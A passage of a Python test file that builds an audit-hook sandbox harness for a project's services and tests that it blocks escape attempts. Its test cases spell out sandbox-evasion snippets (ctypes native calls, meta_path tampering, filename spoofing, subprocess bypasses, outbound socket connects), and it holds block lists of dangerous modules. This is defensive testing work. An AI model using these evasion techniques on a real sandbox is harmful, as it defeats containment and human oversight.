                        elif _type(raw_fn) is _str:
                            fn_str = raw_fn
                        else:
                            fn_str = ""
                        if fn_str and not _loader_ok:
                            if fn_str.startswith("<"):
                                if fn_str not in ("<string>", "<stdin>", "<unknown>"):
                                    hit = f"compile.spoofed_filename:{fn_str}"
                            else:
                                _rp_p = fn_str if fn_str.startswith("/") else (_os_getcwd() + "/" + fn_str)
                                _rp_q = _tuple(_rp_p.split("/"))
                                _rp_acc = ()
                                _rp_hops = 0
                                while _rp_q:
                                    _rp_c = _rp_q[0]
                                    _rp_q = _rp_q[1:]
                                    if not _rp_c or _rp_c == ".":
                                        continue
                                    if _rp_c == "..":
                                        if _rp_acc:
                                            _rp_acc = _rp_acc[:-1]
                                        continue
                                    _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                                    try:
                                        _rp_st = _os_lstat(_rp_cand)
                                    except _OSError:
                                        _rp_acc = _rp_acc + (_rp_c,)
                                        continue
                                    if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                        _rp_hops += 1
                                        if _rp_hops > 64:
                                            _rp_acc = _rp_acc + (_rp_c,)
                                            continue
                                        try:
                                            _rp_lnk = _os_readlink(_rp_cand)
                                        except _OSError:
                                            _rp_acc = _rp_acc + (_rp_c,)
                                            continue
                                        if _rp_lnk.startswith("/"):
                                            _rp_acc = ()
                                        _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                        continue
                                    _rp_acc = _rp_acc + (_rp_c,)
                                real_fn = "/" + "/".join(_rp_acc)
                                matched_protected = real_fn in _PROTECTED_IMPORTER_REALS
                                if not matched_protected:
                                    for sfx in _PROTECTED_FILENAME_SUFFIXES:
                                        if real_fn.endswith(sfx) or fn_str.endswith(sfx):
                                            matched_protected = True
                                            break
                                if matched_protected:
                                    hit = f"compile.spoofed_filename:{fn_str}"
                    elif event == "import":
                        raw_mod = args[0] if args else ""
                        mod = raw_mod if _type(raw_mod) is _str else "<non-str-mod>"
                        origin = args[1] if _len(args) > 1 else None
                        origin_str = origin if _type(origin) is _str else (
                            origin.decode("utf-8", "replace") if _type(origin) is _bytes else ""
                        )
                        root = mod.split(".", 1)[0]
                        if not _machinery_ok:
                            hit = f"import.meta_path_tampered:{mod}"
                        else:
                            native_hit = False
                            if origin is not None:
                                if mod in _NATIVE_SEALED_MODS:
                                    native_hit = True
                                else:
                                    for tok in _NATIVE_SEALED_PATH_TOKENS:
                                        if tok in origin_str:
                                            native_hit = True
                                            break
                            if native_hit:
                                hit = f"import.native_ext:{mod}:{origin_str}"
                            elif (
                                mod in (
                                    "ctypes", "_ctypes", "ctypes.util", "_posixsubprocess",
                                    "subprocess", "psycopg_binary", "psycopg_binary.pq",
                                    "psycopg_c", "psycopg_c.pq", "psycopg.pq.pq_ctypes",
                                    "_interpreters", "_imp",
                                )
                                or mod.startswith("ctypes.")
                            ):
                                try:
                                    raise _StopIter
                                except _StopIter as _e:
                                    f = _e.__traceback__.tb_frame.f_back
                                    _e = None
                                cf = None
                                active_pop_misc = False
                                active_pop_sub = False
                                active_pop_pq = False
                                active_pop_cf = False
                                active_init = False
                                active_util = False
                                while f is not None:
                                    fid = _id(f.f_code)
                                    if cf is None and fid not in _FROZEN_IMPORTLIB_CODE_IDS:
                                        cf = f
                                    for cid, cname in _POP_EXEC_CODE_IDS:
                                        if fid == cid:
                                            if cname == "psycopg.pq.misc":
                                                active_pop_misc = True
                                            elif cname == "subprocess":
                                                active_pop_sub = True
                                            elif cname == "psycopg.pq":
                                                active_pop_pq = True
                                            elif cname == "concurrent.futures":
                                                active_pop_cf = True
                                            elif cname == "importlib":
                                                active_init = True
                                            elif cname == "importlib.util":
                                                active_util = True
                                    f = f.f_back
                                cf_fn = cf.f_code.co_filename if (cf is not None and _type(cf.f_code.co_filename) is _str) else ""
                                cf_nm = cf.f_code.co_name if (cf is not None and _type(cf.f_code.co_name) is _str) else ""
                                cf_glob = cf.f_globals if cf is not None else None
                                cf_file = None
                                if _type(cf_glob) is _dict:
                                    for _k, _v in _dict_items(cf_glob):
                                        if _type(_k) is _str and _k == "__file__":
                                            cf_file = _v
                                            break
                                cf_glob = None
                                _rp_res = ()
                                for _rp_in in (cf_fn if (cf_fn and not cf_fn.startswith("<")) else "", cf_file):
                                    if _type(_rp_in) is not _str or not _rp_in:
                                        _rp_res = _rp_res + ("",)
                                        continue
                                    _rp_p = _rp_in if _rp_in.startswith("/") else (_os_getcwd() + "/" + _rp_in)
                                    _rp_q = _tuple(_rp_p.split("/"))
                                    _rp_acc = ()
                                    _rp_hops = 0
                                    while _rp_q:
                                        _rp_c = _rp_q[0]
                                        _rp_q = _rp_q[1:]
                                        if not _rp_c or _rp_c == ".":
                                            continue
                                        if _rp_c == "..":
                                            if _rp_acc:
                                                _rp_acc = _rp_acc[:-1]
                                            continue
                                        _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                                        try:
                                            _rp_st = _os_lstat(_rp_cand)
                                        except _OSError:
                                            _rp_acc = _rp_acc + (_rp_c,)
                                            continue
                                        if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                                            _rp_hops += 1
                                            if _rp_hops > 64:
                                                _rp_acc = _rp_acc + (_rp_c,)
                                                continue
                                            try:
                                                _rp_lnk = _os_readlink(_rp_cand)
                                            except _OSError:
                                                _rp_acc = _rp_acc + (_rp_c,)
                                                continue
                                            if _rp_lnk.startswith("/"):
                                                _rp_acc = ()
                                            _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                                            continue
                                        _rp_acc = _rp_acc + (_rp_c,)
                                    _rp_res = _rp_res + ("/" + "/".join(_rp_acc),)
                                cpath, cf_file_real = _rp_res
                                if mod in ("ctypes", "_ctypes", "ctypes.util") or mod.startswith("ctypes."):
                                    if not (
                                        mod in ("ctypes", "ctypes.util")
                                        and active_pop_misc
                                        and cf is not None
                                        and cf_nm == "<module>"
                                        and cpath in _PSYCOPG_PQ_MISC_REALS
                                    ):
                                        hit = f"import:{mod}"
                                elif mod == "_posixsubprocess":
                                    if not (
                                        active_pop_sub
                                        and cf is not None
                                        and cf_nm == "<module>"
                                        and cpath == _STDLIB_SUBPROCESS_REAL
                                    ):
                                        hit = f"import:{mod}"
                                elif mod == "subprocess":
                                    if not (
                                        cf is not None
                                        and cf_nm == "<module>"
                                        and cf.f_back is not None
                                        and cpath in _ALLOWED_SUBPROCESS_IMPORTERS
                                        and _type(cf_file) is _str
                                        and cf_file_real == cpath
                                        and _loader_ok
                                    ):
                                        hit = f"import:{mod}"
                                elif mod in ("psycopg_binary", "psycopg_binary.pq", "psycopg_c", "psycopg_c.pq", "psycopg.pq.pq_ctypes"):
                                    if not (
                                        active_pop_pq
                                        and cf is not None
                                        and cpath in _PSYCOPG_PQ_INIT_REALS
                                    ):
                                        hit = f"import:{mod}"
                                elif mod == "_interpreters":
                                    if not (
                                        active_pop_cf
                                        and cf is not None
                                        and cf_nm == "<module>"
                                        and cpath == _STDLIB_CONCURRENT_FUTURES_INIT_REAL
                                    ):
                                        hit = f"import:{mod}"
                                elif mod == "_imp":
                                    allowed_init = (
                                        active_init
                                        and cf is not None
                                        and cf_nm == "<module>"
                                        and cpath == _STDLIB_IMPORTLIB_INIT_REAL
                                    )
                                    allowed_util = (
                                        active_util
                                        and cf is not None
                                        and cf_nm == "<module>"
                                        and (cf_fn == "<frozen importlib.util>" or cpath == _STDLIB_IMPORTLIB_UTIL_REAL)
                                    )
                                    if not (allowed_init or allowed_util):
                                        hit = f"import:{mod}"
                            elif (
                                mod in _BLOCKED_IMPORT_EXACT
                                or mod.startswith("concurrent.interpreters.")
                                or root in _BLOCKED_IMPORT_ROOTS
                                or (_STRICT_IMPORTS and (mod in _STRICT_IMPORT_EXTRA or root in _STRICT_IMPORT_EXTRA))
                            ):
                                hit = f"import:{mod}"
                    elif event == "open":
                        if _len(args) != 3:
                            hit = "open.bad_args"
                        else:
                            path, mode, flags = args
                            _pt = _type(path)
                            _m_lbl = mode if _type(mode) is _str else "<mode>"
                            _fl_lbl = flags if _type(flags) is _int else "<flags>"
                            if _pt is not _str and _pt is not _bytes and _pt is not _int:
                                hit = f"open.untrusted_path_type:{_m_lbl}:{_fl_lbl}"
                            elif _pt is _int and path == _report_fd:
                                hit = f"open.report_fd:{_report_fd}:{_m_lbl}:{_fl_lbl}"
                            else:
                                p_str = path if _pt is _str else (
                                    path.decode("utf-8", "replace") if _pt is _bytes else ""
                                )
                                if p_str and p_str.endswith(_REPORT_FD_PATH_SUFFIX):
                                    hit = f"open.report_fd:{_report_fd}:{_m_lbl}:{_fl_lbl}"
                                else:
                                    mode_write = False
                                    if _type(mode) is _str:
                                        for ch in "wax+":
                                            if ch in mode:
                                                mode_write = True
                                                break
                                    if mode_write or (_type(flags) is _int and _bool(flags & _WRITE_FLAGS)):
                                        hit = f"open.write:{p_str or '<fd>'}:{_m_lbl}:{_fl_lbl}"
                    elif event in _BLOCKED or event.startswith(_BLOCKED_PREFIXES):
                        hit = f"{event}:blocked"
                if hit is not None:
                    _wire_hit = hit.encode("utf-8", "replace")[:200]
                    _frame = b"V:" + _wire_hit.hex().encode("ascii") + b"\\n"
                    try:
                        _st = _os_fstat(_report_fd)
                        if (_st.st_dev, _st.st_ino) != _report_ino:
                            _os_exit(99)
                        _written = _os_write(_report_fd, _frame)
                        if _written != _len(_frame):
                            _os_exit(99)
                    except _BaseException:
                        _os_exit(99)
                    raise _PermissionError("audit-hook-blocked:" + hit)
            finally:
                if _was_gc:
                    _gc_enable()

        _audit_hook.__kwdefaults__["_SELF_CODE_ID"] = id(_audit_hook.__code__)
        for _hook_name, _hook_fn in (("_gc_pre", _gc_pre), ("_dispatch_hook", _dispatch_hook), ("_audit_hook", _audit_hook)):
            if _hook_fn.__closure__ is not None or _hook_fn.__code__.co_freevars or _hook_fn.__code__.co_cellvars:
                raise RuntimeError(f"{_hook_name} must have zero closure or cell variables")
            for _hk, _hv in (_hook_fn.__kwdefaults__ or {}).items():
                if isinstance(_hv, (list, set, dict, _types.FunctionType)):
                    raise RuntimeError(f"{_hook_name}.__kwdefaults__[{_hk!r}] has forbidden mutable/FunctionType: {type(_hv)}")

        _sys.addaudithook(_gc_pre)
        _sys.addaudithook(_dispatch_hook)
        _sys.addaudithook(_audit_hook)

        def _make_blocked_guard(_event_name, _audit=_raw_audit, _pe=PermissionError):
            def _guarded(*a, **kw):
                _audit(_event_name, a, kw)
                raise _pe(f"audit-hook-blocked:{_event_name}")
            return _guarded

        _sys.addaudithook = _make_blocked_guard("sys.addaudithook")

        for _gfn in ("set_threshold", "enable", "set_debug"):
            if hasattr(_gc_mod, _gfn):
                setattr(_gc_mod, _gfn, _make_blocked_guard(f"gc.{_gfn}"))

        for _mod in (_os, _sys.modules.get("posix")):
            if _mod is None:
                continue
            for _fn_name in ("mkfifo", "mknod", "openpty", "_exit", "umask", "chdir", "fchdir", "sendfile"):
                if hasattr(_mod, _fn_name):
                    setattr(_mod, _fn_name, _make_blocked_guard(f"os.{_fn_name}"))
            if hasattr(_mod, "dup"):
                setattr(_mod, "dup", _os_dup_stub)
            if hasattr(_mod, "dup2"):
                setattr(_mod, "dup2", _os_dup2_stub)
            if hasattr(_mod, "close"):
                setattr(_mod, "close", _os_close_stub)
            if hasattr(_mod, "closerange"):
                setattr(_mod, "closerange", _os_closerange_stub)

        for _smod in (_signal_mod, _signal_c_mod):
            if _smod is None:
                continue
            for _sfn in (
                "alarm", "setitimer", "raise_signal", "pthread_kill",
                "pthread_sigmask", "set_wakeup_fd", "siginterrupt",
                "sigwait", "sigwaitinfo", "sigtimedwait", "pause",
            ):
                if hasattr(_smod, _sfn):
                    setattr(_smod, _sfn, _make_blocked_guard(f"signal.{_sfn}"))
                    _wrapped_fn = getattr(_smod, _sfn)
                    if hasattr(_wrapped_fn, "__wrapped__"):
                        delattr(_wrapped_fn, "__wrapped__")
        if _signal_c_mod is not None and hasattr(_signal_c_mod, "signal"):
            setattr(_signal_c_mod, "signal", _signal_stub)
        if hasattr(_signal_mod.signal, "__wrapped__"):
            delattr(_signal_mod.signal, "__wrapped__")

        for _tfn in ("settrace", "setprofile", "settrace_all_threads", "setprofile_all_threads"):
            if hasattr(_threading, _tfn):
                setattr(_threading, _tfn, _make_blocked_guard(f"threading.{_tfn}"))

        _orig_globals = globals()
        _builtins_ref = _orig_globals["__builtins__"]
        _orig_globals.clear()
        _orig_globals["__builtins__"] = _builtins_ref
        _sys.modules["__main__"] = _snippet_main

        return _HarnessContext()

    with _install_harness() as _h:
        exec(*globals().pop("_h"))
""")


def _run_under_audit_hook(snippet: str, extra_env: dict[str, str] | None = None) -> dict:
    nonce = secrets.token_hex(16)
    report_r, report_w = os.pipe()
    env = {
        **os.environ,
        "PYTHONPATH": str(REPO),
        "PYTHONDONTWRITEBYTECODE": "1",
        "AUDIT_SNIPPET": snippet,
        "AUDIT_NONCE": nonce,
        "AUDIT_REPORT_FD": str(report_w),
        **(extra_env or {}),
    }
    pipe_chunks: list[bytes] = []

    def _drain_pipe() -> None:
        try:
            while True:
                chunk = os.read(report_r, 65536)
                if not chunk:
                    break
                pipe_chunks.append(chunk)
        finally:
            os.close(report_r)

    reader = threading.Thread(target=_drain_pipe, daemon=True)
    try:
        proc = subprocess.Popen(
            [sys.executable, "-B", "-"],
            cwd=str(REPO),
            env=env,
            pass_fds=(report_w,),
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
    except BaseException:
        os.close(report_r)
        os.close(report_w)
        raise
    os.close(report_w)
    reader.start()
    try:
        stdout_b, stderr_b = proc.communicate(
            input=_AUDIT_HARNESS.encode("utf-8"),
            timeout=30,
        )
    except subprocess.TimeoutExpired:
        proc.kill()
        try:
            proc.communicate()
        finally:
            if proc.stdin is not None and not proc.stdin.closed:
                proc.stdin.close()
        reader.join(timeout=5)
        raise
    reader.join(timeout=5)
    if reader.is_alive():
        raise AssertionError("audit pipe reader did not reach EOF after child exit")
    stdout_s = stdout_b.decode("utf-8", "replace")
    stderr_s = stderr_b.decode("utf-8", "replace")
    if proc.returncode != 0:
        raise AssertionError(f"audit subprocess exited {proc.returncode}:\n{stdout_s}\n{stderr_s}")

    raw_report = b"".join(pipe_chunks)
    if not raw_report.endswith(b"\n"):
        raise AssertionError(f"audit pipe truncated or empty ({raw_report!r}); stderr={stderr_s}")
    violations: list[str] = []
    end_records: list[tuple[str, str | None]] = []
    for line in raw_report.splitlines():
        if line.startswith(b"V:"):
            try:
                violations.append(bytes.fromhex(line[2:].decode("ascii")).decode("utf-8", "replace"))
            except ValueError as exc:
                raise AssertionError(f"corrupt violation frame on audit pipe: {line!r}") from exc
        elif line.startswith(b"E:"):
            parts = line.split(b":", 2)
            if len(parts) != 3:
                raise AssertionError(f"malformed END frame on audit pipe: {line!r}")
            got_nonce = parts[1].decode("ascii", "replace")
            err_hex = parts[2]
            try:
                err_str = bytes.fromhex(err_hex.decode("ascii")).decode("utf-8", "replace") if err_hex else None
            except ValueError as exc:
                raise AssertionError(f"corrupt error payload on audit pipe: {line!r}") from exc
            end_records.append((got_nonce, err_str))
        else:
            raise AssertionError(f"unexpected frame on audit pipe (tampered?): {line!r}")

    if len(end_records) != 1 or end_records[0][0] != nonce:
        raise AssertionError(f"audit pipe END nonce mismatch or missing/duplicate: {end_records!r}")
    return {
        "nonce": nonce,
        "prehook_clean": True,
        "violations": violations,
        "error": end_records[0][1],
    }




# ── Test Suites ───────────────────────────────────────────────────────────────


class Layer2AuditHookHermeticityTest(unittest.TestCase):
    """Layer 2: subprocess-isolated CPython sys.addaudithook hermeticity & witnesses."""

    def test_prehook_sys_modules_clean_before_audit_hook_installed(self):
        result = _run_under_audit_hook(textwrap.dedent("""\
            import sys
            for mod in ("ctypes", "_ctypes", "ctypes.util", "subprocess", "_posixsubprocess",
                        "psycopg", "psycopg_binary", "psycopg_c", "psycopg_pool",
                        "socket", "_socket", "ssl", "_ssl",
            "asyncio.runners", "asyncio.events", "asyncio.base_events",
                        "asyncio.selector_events", "asyncio.unix_events", "http", "http.client",
                        "urllib", "httpx", "httpcore", "sqlite3", "_sqlite3", "anyio"):
                assert mod not in sys.modules, f"{mod} pre-loaded in sys.modules"
        """))
        self.assertTrue(result["prehook_clean"])
        self.assertIsNone(result["error"], result)
        self.assertEqual(result["violations"], [])

    def test_audit_harness_launch_argv_stays_below_linux_max_arg_strlen(self):
        # Regression: Linux MAX_ARG_STRLEN is 131_072 bytes per argv element;
        # passing _AUDIT_HARNESS (~171 KiB) via `-c` raises OSError(E2BIG) on Linux CI.
        from unittest import mock

        real_popen = subprocess.Popen
        captured_argvs: list[list[str]] = []

        def _spy_popen(*a, **kw):
            args = a[0] if a else kw["args"]
            captured_argvs.append([str(x) for x in args])
            return real_popen(*a, **kw)

        with mock.patch.object(subprocess, "Popen", side_effect=_spy_popen):
            result = _run_under_audit_hook("assert 1 + 1 == 2\n")

        self.assertEqual(len(captured_argvs), 1, captured_argvs)
        argv = captured_argvs[0]
        self.assertGreaterEqual(len(argv), 2, argv)
        for idx, arg in enumerate(argv):
            arg_bytes = len(arg.encode("utf-8"))
            self.assertLess(
                arg_bytes,
                4096,
                f"argv[{idx}] is {arg_bytes} bytes (>= 4096; Linux MAX_ARG_STRLEN is 131072)",
            )
        self.assertTrue(result["prehook_clean"], result)
        self.assertIsNone(result["error"], result)
        self.assertEqual(result["violations"], [], result)

    def test_importing_and_exercising_understand_api_evals_and_wire_fixtures_emits_zero_violations(self):
        snippet = textwrap.dedent(f"""\
            import datetime, http.client, importlib, os, pathlib, sys
            from unittest import mock

            for m in ("packages.spine.understand.contracts", "packages.spine.understand.taxonomy",
                      "packages.spine.understand.prompts", "packages.spine.understand.router",
                      "packages.spine.understand.provider", "packages.spine.understand.client",
                      "packages.spine.understand.pipeline", "packages.spine.understand.spend",
                      "packages.spine.understand.runs", "packages.spine.api.app"):
                importlib.import_module(m)
            for py in sorted(pathlib.Path("evals").rglob("*.py")):
                if not py.name.startswith("test_"):
                    importlib.import_module(".".join(py.with_suffix("").parts))

            import io, json
            from fastapi.testclient import TestClient
            from packages.spine.api.app import app
            from packages.spine.understand import prompts, router, runs

            def _sse(frames, tail=b""):
                body = b"".join(b"data: " + json.dumps(f).encode("utf-8") + b"\\n\\n" for f in frames) + tail
                return b"HTTP/1.1 200 OK\\r\\nContent-Type: text/event-stream\\r\\nConnection: close\\r\\n\\r\\n" + body

            def _make_conn(resp_bytes, sink):
                class _Sock:
                    def __init__(self):
                        self._w = bytearray()
                    def settimeout(self, t):
                        pass
                    def sendall(self, data):
                        self._w.extend(data)
                    def makefile(self, mode="r", *a, **kw):
                        return io.BytesIO(resp_bytes)
                    def close(self):
                        sink.append(bytes(self._w))
                class _Conn(http.client.HTTPConnection):
                    def __init__(self, host, port=None, timeout=None, **kw):
                        super().__init__(host, port=port, timeout=timeout)
                    def connect(self):
                        self.sock = _Sock()
                return _Conn

            r = prompts.render_report(
                received=datetime.datetime(2026, 8, 14, 2, 14, 0, tzinfo=datetime.timezone.utc),
                channel="member_web", verification="authenticated_member",
                words="Aspen Hall lift stalled; {FICTIONAL_EMAIL} / {FICTIONAL_PHONE}.",
            )
            p = runs.Prompt(prompts.STANDING_INSTRUCTION, r)
            assert len(runs.prompt_hash(p)) == 32

            with TestClient(app) as c:
                assert (
                    c.get("/healthz").status_code,
                    c.get("/openapi.json").status_code,
                    c.get("/api/console/health").status_code,
                ) == (200, 200, 401)

            # Legitimate provider calls + local loopback fixture run cleanly under the audit hook.
            for prov_name, spec in router.PROVIDERS.items():
                captured = []
                model_id = "claude-haiku-4-5" if spec.wire == "anthropic" else "kimi-k2"
                if spec.wire == "anthropic":
                    resp = _sse([
                        {{"type": "message_start", "message": {{"model": model_id, "usage": {{"input_tokens": 5, "output_tokens": 1}}}}}},
                        {{"type": "content_block_delta", "delta": {{"type": "text_delta", "text": json.dumps({{"ok": True}})}}}},
                        {{"type": "message_delta", "delta": {{"stop_reason": "end_turn"}}, "usage": {{"output_tokens": 3}}}},
                        {{"type": "message_stop"}},
                    ])
                else:
                    resp = _sse([
                        {{"model": model_id, "choices": [{{"delta": {{"content": json.dumps({{"ok": True}})}}}}]}},
                        {{"model": model_id, "usage": {{"prompt_tokens": 5, "completion_tokens": 3}}}},
                    ], tail=b"data: [DONE]\\n\\n")
                with mock.patch.object(http.client, "HTTPSConnection", _make_conn(resp, captured)):
                    call = router.build_call(provider=prov_name, model=model_id, first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=256)
                    res = call("u1", p, lambda: None)
                assert res.output == {{"ok": True}} and len(captured) == 1

            lb_captured = []
            lb_resp = _sse([
                {{"model": "kimi-k2", "choices": [{{"delta": {{"content": json.dumps({{"ok": True}})}}}}]}},
                {{"model": "kimi-k2", "usage": {{"prompt_tokens": 5, "completion_tokens": 3}}}},
            ], tail=b"data: [DONE]\\n\\n")
            with mock.patch.object(http.client, "HTTPConnection", _make_conn(lb_resp, lb_captured)):
                lb_call = router.build_call(provider="fireworks", model="kimi-k2", first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=256, host="127.0.0.1", port=18080, tls=False)
                assert lb_call("u1", p, lambda: None).output == {{"ok": True}} and len(lb_captured) == 1

            # Native FFI / libpq / httpcore modules remain absent from sys.modules after full exercise.
            for forbidden in ("ctypes", "_ctypes", "ctypes.util", "_posixsubprocess",
                              "psycopg_binary", "psycopg_binary.pq", "psycopg_c", "psycopg_c.pq", "httpcore", "_posixshmem"):
                assert forbidden not in sys.modules, f"{{forbidden}} leaked into sys.modules"
        """)
        provider_env = {spec.key_env: FICTIONAL_TOKEN for spec in u_router.PROVIDERS.values()}
        result = _run_under_audit_hook(snippet, extra_env=provider_env)
        self.assertTrue(result["prehook_clean"])
        self.assertIsNone(result["error"], f"unexpected error under audit hook: {result}")
        self.assertEqual(result["violations"], [])

    def test_r3_p0_5_witnesses_ctypes_subprocess_libpq_and_evasion_are_caught(self):
        # Every Side-Kick R3 [P0-5] witness (both standalone and post-import) must fail closed.
        for label, code, prefix in (
            # Direct pre-hook-bypass witnesses (previously escaped because harness pre-imported ctypes.util).
            ("direct_import_ctypes", "import ctypes", "import:ctypes"),
            ("direct_import_underscore_ctypes", "import _ctypes", "import:_ctypes"),
            ("direct_import_ctypes_util", "import ctypes.util", "import:ctypes.util"),
            ("direct_import_subprocess", "import subprocess", "import:subprocess"),
            ("direct_import_posixsubprocess", "import _posixsubprocess", "import:_posixsubprocess"),
            ("combined_r3_witness_1", "import ctypes; import _ctypes; import subprocess", "import:ctypes"),
            ("direct_find_library", "import ctypes.util; ctypes.util.find_library('c')", "import:ctypes.util"),
            ("direct_cfunctype", "import ctypes; ctypes.CFUNCTYPE(ctypes.c_int)(ctypes._memmove_addr)", "import:ctypes"),
            ("direct_cdll", "import ctypes; ctypes.CDLL(None).getpid()", "import:ctypes"),
            ("direct_pythonapi", "import ctypes; ctypes.pythonapi.Py_GetVersion", "import:ctypes"),
            # Post-psycopg / post-pipeline attempts against ctypes & sealed stubs.
            ("post_pipeline_import_ctypes", "import packages.spine.understand.pipeline; import ctypes", "import:ctypes"),
            ("post_pipeline_import_underscore_ctypes", "import packages.spine.understand.pipeline; import _ctypes", "import:_ctypes"),
            ("post_pipeline_import_ctypes_util", "import packages.spine.understand.pipeline; import ctypes.util", "import:ctypes.util"),
            ("post_psycopg_misc_find_library", "import psycopg.pq.misc; psycopg.pq.misc.ctypes.util.find_library('c')", "ctypes.util.find_library:"),
            ("post_psycopg_find_libpq_full_path", "import psycopg.pq.misc; psycopg.pq.misc.find_libpq_full_path()", "ctypes.util.find_library:"),
            ("post_psycopg_misc_cfunctype", "import psycopg.pq.misc; psycopg.pq.misc.ctypes.CFUNCTYPE(int)(0)", "ctypes.CFUNCTYPE:"),
            ("post_psycopg_misc_cdll", "import psycopg.pq.misc; psycopg.pq.misc.ctypes.CDLL(None)", "ctypes.dlopen:"),
            ("post_psycopg_misc_pythonapi", "import psycopg.pq.misc; _ = psycopg.pq.misc.ctypes.pythonapi", "ctypes.dlsym:"),
            # Native libpq (psycopg) outbound connects (standalone + post-pipeline + async + direct PGconn).
            ("r3_witness_3_psycopg_connect", "import psycopg; psycopg.connect('host=127.0.0.1 port=1 connect_timeout=1')", "psycopg.libpq.connect:"),
            ("post_pipeline_psycopg_connect", "import packages.spine.understand.pipeline, psycopg; psycopg.connect('host=198.51.100.1 port=5432 connect_timeout=1')", "psycopg.libpq.connect:"),
            ("psycopg_async_connect", "import asyncio, psycopg; asyncio.run(psycopg.AsyncConnection.connect('host=127.0.0.1 port=1 connect_timeout=1'))", "psycopg.libpq.connect:"),
            ("psycopg_pgconn_connect", "import psycopg.pq; psycopg.pq.PGconn.connect(b'host=127.0.0.1 port=1')", "psycopg.libpq.connect:"),
            ("psycopg_pgconn_connect_start", "import psycopg.pq; psycopg.pq.PGconn.connect_start(b'host=127.0.0.1 port=1')", "psycopg.libpq.connect:"),
            ("psycopg_pgconn_ping", "import psycopg.pq; psycopg.pq.PGconn.ping(b'host=127.0.0.1 port=1')", "psycopg.libpq.connect:"),
            ("psycopg_pgcancelconn", "import psycopg.pq; psycopg.pq.PGcancelConn()", "psycopg.libpq.connect:"),
            ("direct_import_psycopg_binary_pq", "import psycopg_binary.pq", "import:psycopg_binary"),
            ("direct_import_psycopg_c_pq", "import psycopg_c.pq", "import:psycopg_c"),
            ("direct_import_psycopg_pq_ctypes", "import psycopg.pq.pq_ctypes", "import:psycopg.pq.pq_ctypes"),
            ("direct_import_psycopg_pool", "import psycopg_pool", "import:psycopg_pool"),
            # Post-api.app / post-evals subprocess & _posixsubprocess execution escapes.
            ("post_evals_subprocess_popen", "import evals.run_evals, subprocess; subprocess.Popen(['/bin/echo', 'hi'])", "subprocess.Popen:"),
            ("post_evals_subprocess_run", "import evals.run_evals, subprocess; subprocess.run(['/bin/echo', 'hi'])", "subprocess.Popen:"),
            ("post_evals_fork_exec", "import evals.run_evals, subprocess; subprocess._fork_exec([b'/bin/echo'], [b'/bin/echo'], True, (), None, None, -1, -1, -1, -1, -1, -1, -1, -1, False, False, 0, None, None, None, -1, None, False)", "subprocess.Popen:"),
            ("post_evals_import_posixsubprocess", "import evals.run_evals; import _posixsubprocess", "import:_posixsubprocess"),
            # Audit/meta_path evasion attempts: meta_path removal, compile filename spoofing, direct ExtensionFileLoader, raw ctypes audit events.
            ("evasion_meta_path_pop", "import sys; sys.meta_path.pop(0); import ctypes", "import.meta_path_tampered:"),
            ("evasion_compile_spoof_psycopg_misc", "exec(compile('import ctypes.util', '/fake/psycopg/pq/misc.py', 'exec'))", "compile.spoofed_filename:"),
            ("evasion_compile_spoof_subprocess", "exec(compile('import _posixsubprocess', '/fake/subprocess.py', 'exec'))", "compile.spoofed_filename:"),
            ("evasion_codetype_spoof_ctypes", "import types\ndef _f():\n    import ctypes.util\ntypes.FunctionType(_f.__code__.replace(co_filename='/fake/psycopg/pq/misc.py', co_name='<module>'), {})()", ("code.__new__:", "import:ctypes.util")),
            ("evasion_extension_loader_ctypes", "import importlib.machinery; loader = importlib.machinery.ExtensionFileLoader('_ctypes', '/nonexistent/_ctypes.so'); loader.create_module(importlib.machinery.ModuleSpec('_ctypes', loader, origin='/nonexistent/_ctypes.so'))", ("import.native_ext:_ctypes", "_imp.create_dynamic:")),
            ("evasion_extension_loader_cython_pq", "import importlib.machinery; loader = importlib.machinery.ExtensionFileLoader('pq', '/nonexistent/psycopg_binary/pq.cpython-312-darwin.so'); loader.create_module(importlib.machinery.ModuleSpec('pq', loader, origin='/nonexistent/psycopg_binary/pq.cpython-312-darwin.so'))", ("import.native_ext:pq:", "_imp.create_dynamic:")),
            ("evasion_subprocess_execute_child_bypass", "import asyncio, subprocess\np = object.__new__(subprocess.Popen)\np._child_created = False\np._execute_child(['/bin/echo', 'x'], '/bin/echo', None, True, (), None, None, None, 0, False, -1, -1, -1, -1, -1, -1, True, None, None, None, -1, False, -1)", ("os.posix_spawn:", "subprocess.Popen:", "os.fork:")),
            ("raw_ctypes_dlopen_audit_event", "import sys; sys.audit('ctypes.dlopen', None)", "ctypes.dlopen:"),
            ("raw_ctypes_dlsym_audit_event", "import sys; sys.audit('ctypes.dlsym', None, 'Py_GetVersion')", "ctypes.dlsym:"),
            ("raw_ctypes_call_function_audit_event", "import sys; sys.audit('ctypes.call_function', 0, ())", "ctypes.call_function:"),
        ):
            with self.subTest(case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(res["prehook_clean"], res)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], f"{label} did not raise PermissionError: {res!r}")

    def test_negative_witness_sockets_dns_http_httpx_urllib_and_threads_are_caught(self):
        for label, code, prefixes in (
            (
                "gi_frame_socket_connect",
                'def _g(): yield 1\ng = _g(); next(g)\ns = g.gi_frame.f_builtins["__import__"]("socket").socket()\ntry: s.connect(("198.51.100.1", 443))\nfinally: s.close()\n',
                ("socket.connect:198.51.100.1",),
            ),
            (
                "socket_connect_ex",
                'import socket\ns = socket.socket()\ntry: s.connect_ex(("198.51.100.1", 443))\nfinally: s.close()\n',
                ("socket.connect:198.51.100.1",),
            ),
            (
                "socket_loopback_connect",
                'import socket\ns = socket.socket()\ntry: s.connect(("127.0.0.1", 80))\nfinally: s.close()\n',
                ("socket.connect:127.0.0.1",),
            ),
            (
                "socket_unix_connect",
                'import socket\ns = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\ntry: s.connect("/tmp/nonexistent-exfil.sock")\nfinally: s.close()\n',
                ("socket.connect:/tmp/nonexistent-exfil.sock",),
            ),
            (
                "socket_sendto",
